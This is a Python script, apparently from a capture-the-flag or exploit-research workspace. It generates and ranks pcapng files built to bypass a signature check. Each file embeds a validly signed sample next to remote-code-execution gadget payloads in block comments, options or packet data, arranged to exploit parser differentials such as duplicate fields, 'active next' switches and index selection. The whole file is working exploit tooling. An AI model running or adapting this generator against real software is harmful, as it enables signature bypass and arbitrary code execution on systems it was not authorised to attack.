#!/usr/bin/env python3
"""Build a compact queue for pcapng block/option parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-pcapng-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def pad4(data: bytes) -> bytes:
    return data + b"\x00" * ((4 - len(data) % 4) % 4)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown pcapng value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def option(code: int, value: bytes) -> bytes:
    return struct.pack("<HH", code, len(value)) + pad4(value)


def options_for_fields(fields: list[tuple[str, bytes]], value_mode: str, option_mode: str) -> bytes:
    out = bytearray()
    for idx, (name, value) in enumerate(fields):
        if option_mode == "comments":
            out.extend(option(1, field_value(name, value, value_mode)))
        elif option_mode == "custom_codes":
            out.extend(option(2988 + idx % 8, field_value(name, value, value_mode)))
        else:
            raise ValueError(f"unknown pcapng option mode {option_mode}")
    out.extend(struct.pack("<HH", 0, 0))
    return bytes(out)


def block(block_type: int, body: bytes) -> bytes:
    total_len = len(body) + 12
    return struct.pack("<II", block_type, total_len) + body + struct.pack("<I", total_len)


def shb(options: bytes = b"") -> bytes:
    body = struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1) + options
    return block(0x0A0D0D0A, body)


def idb(options: bytes = b"") -> bytes:
    body = struct.pack("<HHI", 147, 0, 65535) + options
    return block(0x00000001, body)


def epb(packet_data: bytes = b"", options: bytes = b"") -> bytes:
    padded_packet = pad4(packet_data)
    body = struct.pack("<IIIII", 0, 0, 0, len(packet_data), len(packet_data)) + padded_packet + options
    return block(0x00000006, body)


def make_pcapng(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str, option_mode: str) -> bytes:
    if container_kind == "shb_comments":
        return shb(b"".join(options_for_fields(group, value_mode, option_mode) for group in groups)) + idb()
    if container_kind == "idb_comments":
        return shb() + b"".join(idb(options_for_fields(group, value_mode, option_mode)) for group in groups)
    if container_kind == "epb_comments":
        return shb() + idb() + b"".join(epb(b"", options_for_fields(group, value_mode, option_mode)) for group in groups)
    if container_kind == "packet_payloads":
        return shb() + idb() + b"".join(epb(fields_text(group, value_mode), b"") for group in groups)
    if container_kind == "mixed_packet_and_options":
        first = groups[:1]
        rest = groups[1:] or groups[:1]
        return shb() + idb() + b"".join(epb(fields_text(group, value_mode), b"") for group in first) + b"".join(epb(b"", options_for_fields(group, value_mode, option_mode)) for group in rest)
    raise ValueError(f"unknown pcapng container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"epb_comments", "packet_payloads", "mixed_packet_and_options"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        f"option_mode:{rec.get('option_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, option_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, option_mode, make_pcapng(container_kind, groups, value_mode, option_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["shb_comments", "idb_comments", "epb_comments", "packet_payloads", "mixed_packet_and_options"]
    value_modes = ["bare", "lines", "nullsep"]
    option_modes = ["comments", "custom_codes"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for option_mode in option_modes:
                for fieldset, payload_key, digest_key in fieldsets:
                    valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                    rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                    add_row(rows, "pcapng_valid_then_rce_blocks", fieldset, container_kind, value_mode, option_mode, [valid_fields, rce_fields])
                    add_row(rows, "pcapng_rce_then_valid_blocks", fieldset, container_kind, value_mode, option_mode, [rce_fields, valid_fields])
                    add_row(rows, "pcapng_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, option_mode, [[*valid_fields, *rce_fields]])
                    add_row(
                        rows,
                        "pcapng_active_next_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        option_mode,
                        [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                    )
                    add_row(
                        rows,
                        "pcapng_index_one_split",
                        fieldset,
                        container_kind,
                        value_mode,
                        option_mode,
                        [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                    )
                add_row(rows, "pcapng_full_inner_valid_then_rce_blocks", "inner", container_kind, value_mode, option_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
                add_row(rows, "pcapng_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, option_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
                add_row(rows, "pcapng_full_inner_active_next", "inner", container_kind, value_mode, option_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
                add_row(rows, "pcapng_full_inner_index_one", "inner", container_kind, value_mode, option_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, option_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_pcapng_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{option_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_pcapng",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "option_mode": option_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in pcapng comments/options/packet payloads to target pcapng parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_pcapng_rank"] = idx
        rec["inner_pcapng_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "option_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("option_modes", str(rec.get("option_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
